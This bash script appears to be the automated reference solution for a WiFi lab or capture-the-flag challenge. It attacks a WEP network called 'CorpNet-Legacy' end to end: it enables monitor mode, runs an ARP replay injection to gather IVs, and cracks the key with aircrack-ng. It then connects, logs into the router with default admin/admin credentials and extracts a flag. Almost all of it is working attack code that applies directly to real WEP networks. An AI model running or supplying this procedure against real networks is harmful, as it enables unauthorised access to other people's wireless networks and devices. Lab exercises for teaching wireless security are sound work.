#!/bin/bash
# =============================================================
# WEP AUTOMATED SOLVE SCRIPT (for reference / verification)
# Run from the attacker container: bash /opt/scripts/solve-wep.sh
# =============================================================
set -e

CAPTURE_IFACE="wlan1"
REPLAY_IFACE="wlan2"
LOOT="/opt/loot"
SESSION="solve-wep"
BSSID="DC:A6:32:F1:4E:C1"
CHANNEL=3
mkdir -p "$LOOT"

# Kill any leftover tmux sessions and stale files
tmux kill-session -t "$SESSION" 2>/dev/null || true
tmux kill-session -t "${SESSION}-arp" 2>/dev/null || true
rm -f "$LOOT/wep_scan"* "$LOOT/wep_capture"* replay_arp-*.cap 2>/dev/null || true

echo "========================================="
echo "  WiFi Lab — WEP Automated Solve Script"
echo "========================================="

# Step 1: Put both interfaces in monitor mode on channel 3
echo "[1/5] Enabling monitor mode on channel $CHANNEL..."
for iface in "$CAPTURE_IFACE" "$REPLAY_IFACE"; do
    ip link set "$iface" down
    iw dev "$iface" set type monitor
    ip link set "$iface" up
    iw dev "$iface" set channel "$CHANNEL"
done
sleep 1
echo "    $CAPTURE_IFACE (capture) + $REPLAY_IFACE (replay)"

# Step 2: Find the client MAC
echo "[2/5] Scanning for CorpNet-Legacy client..."
tmux new-session -d -s "$SESSION" \
    "airodump-ng -c $CHANNEL --bssid $BSSID --output-format csv -w $LOOT/wep_scan $CAPTURE_IFACE 2>/dev/null"

TIMEOUT=60
ELAPSED=0
CLIENT_MAC=""
while [ -z "$CLIENT_MAC" ]; do
    sleep 3
    ELAPSED=$((ELAPSED + 3))
    if [ -f "$LOOT/wep_scan-01.csv" ]; then
        CLIENT_MAC=$(awk -F',' -v bssid="$BSSID" '
            $6 ~ bssid && $1 !~ bssid { gsub(/^ +| +$/, "", $1); print $1; exit }
        ' "$LOOT/wep_scan-01.csv" 2>/dev/null)
    fi
    if [ "$ELAPSED" -ge "$TIMEOUT" ]; then
        echo "    [!] Could not find client. ARP replay may be slow without it."
        break
    fi
    printf "    Waiting... (%ds)\r" "$ELAPSED"
done
echo ""

tmux send-keys -t "$SESSION" C-c
sleep 2
tmux kill-session -t "$SESSION" 2>/dev/null || true

echo "    BSSID:  $BSSID"
echo "    Client: ${CLIENT_MAC:-not found}"

if [ -z "$CLIENT_MAC" ]; then
    echo "[!] No client found. Cannot do ARP replay without client MAC."
    exit 1
fi

# Step 3: Capture IVs with airodump-ng + ARP replay using client's MAC
echo "[3/5] Capturing WEP IVs (ARP replay attack)..."

# Start airodump-ng capture
tmux new-session -d -s "$SESSION" \
    "airodump-ng -c $CHANNEL --bssid $BSSID -w $LOOT/wep_capture $CAPTURE_IFACE"
sleep 3

# ARP replay on second interface using the client's MAC (already associated)
# Run from /opt/loot (writable) — aireplay-ng writes replay_arp-*.cap to cwd
tmux new-session -d -s "${SESSION}-arp" \
    "cd $LOOT && while true; do aireplay-ng -3 -b $BSSID -h $CLIENT_MAC $REPLAY_IFACE; sleep 2; done"

# Poll: count IVs from the CSV log and try cracking periodically
echo "    ARP replay running (tmux: ${SESSION}-arp)"
echo "    Waiting for enough IVs to crack..."
TIMEOUT=300
ELAPSED=0
CRACKED=0
while [ "$CRACKED" -eq 0 ] && [ "$ELAPSED" -lt "$TIMEOUT" ]; do
    sleep 20
    ELAPSED=$((ELAPSED + 20))

    if [ -f "$LOOT/wep_capture-01.cap" ]; then
        # Count data packets from the airodump CSV (column 5 = #Data)
        DATA_COUNT=$(awk -F',' -v bssid="$BSSID" '$1 ~ bssid { gsub(/ /,"",$5); print $5; exit }' \
            "$LOOT/wep_capture-01.csv" 2>/dev/null || echo "0")
        printf "    %ds — ~%s data packets\n" "$ELAPSED" "${DATA_COUNT:-0}"

        # Try cracking — write output to file to avoid ncurses issues
        aircrack-ng -b "$BSSID" -q "$LOOT/wep_capture-01.cap" > /tmp/crack_result.txt 2>&1 || true
        if grep -q "KEY FOUND" /tmp/crack_result.txt 2>/dev/null; then
            CRACKED=1
        fi
    else
        printf "    %ds — waiting for capture file...\n" "$ELAPSED"
    fi
done

# Stop capture and replay
tmux kill-session -t "${SESSION}-arp" 2>/dev/null || true
tmux send-keys -t "$SESSION" C-c
sleep 2
tmux kill-session -t "$SESSION" 2>/dev/null || true

# Step 4: Extract the key
echo "[4/5] Cracking WEP key..."
if [ "$CRACKED" -eq 0 ]; then
    echo "[!] Could not crack after ${TIMEOUT}s. Try manually — see /opt/cheatsheet.txt"
    exit 1
fi

KEY=$(sed -n 's/.*KEY FOUND! \[ \(.*\) \]/\1/p' /tmp/crack_result.txt | tail -1 | tr -d ' ')
echo "    Cracked key: $KEY"

if [ -z "$KEY" ]; then
    echo "[!] Could not parse key."
    exit 1
fi

# Step 5: Connect and get the flag
echo "[5/5] Connecting to CorpNet-Legacy and getting flag..."
ip link set "$CAPTURE_IFACE" down
iw dev "$CAPTURE_IFACE" set type managed
ip link set "$CAPTURE_IFACE" up
ip link set "$REPLAY_IFACE" down
iw dev "$REPLAY_IFACE" set type managed
ip link set "$REPLAY_IFACE" up
sleep 1

KEY_NOCOLON=$(echo "$KEY" | tr -d ':')

# Use wpa_supplicant for WEP (iwconfig is unreliable on modern kernels)
killall wpa_supplicant 2>/dev/null || true
cat > /tmp/wep.conf <<WEPEOF
network={
    ssid="CorpNet-Legacy"
    key_mgmt=NONE
    wep_key0=$KEY_NOCOLON
    wep_tx_keyidx=0
}
WEPEOF
wpa_supplicant -B -i "$CAPTURE_IFACE" -c /tmp/wep.conf -D nl80211
sleep 5
dhclient "$CAPTURE_IFACE" 2>/dev/null || true
sleep 3

MY_IP=$(ip addr show "$CAPTURE_IFACE" | grep "inet " | awk '{print $2}' | cut -d/ -f1)
echo "    Got IP: $MY_IP"

if [ -z "$MY_IP" ]; then
    echo "[!] Could not get IP. Try connecting manually."
    exit 1
fi

FLAG=$(curl -s -c /tmp/wep_cookies -b /tmp/wep_cookies \
    -d "username=admin&password=admin" \
    -L http://10.0.1.1/login | grep -oP 'FLAG\{[^}]+\}' || true)

if [ -n "$FLAG" ]; then
    echo ""
    echo "========================================="
    echo "  FLAG CAPTURED: $FLAG"
    echo "========================================="
else
    echo "[!] Could not extract flag. Try manually: curl http://10.0.1.1/"
fi

# Cleanup
killall wpa_supplicant 2>/dev/null || true
rm -f "$LOOT/wep_scan"* replay_arp-*.cap /tmp/crack_result.txt /tmp/wep.conf /tmp/wep_cookies 2>/dev/null || true
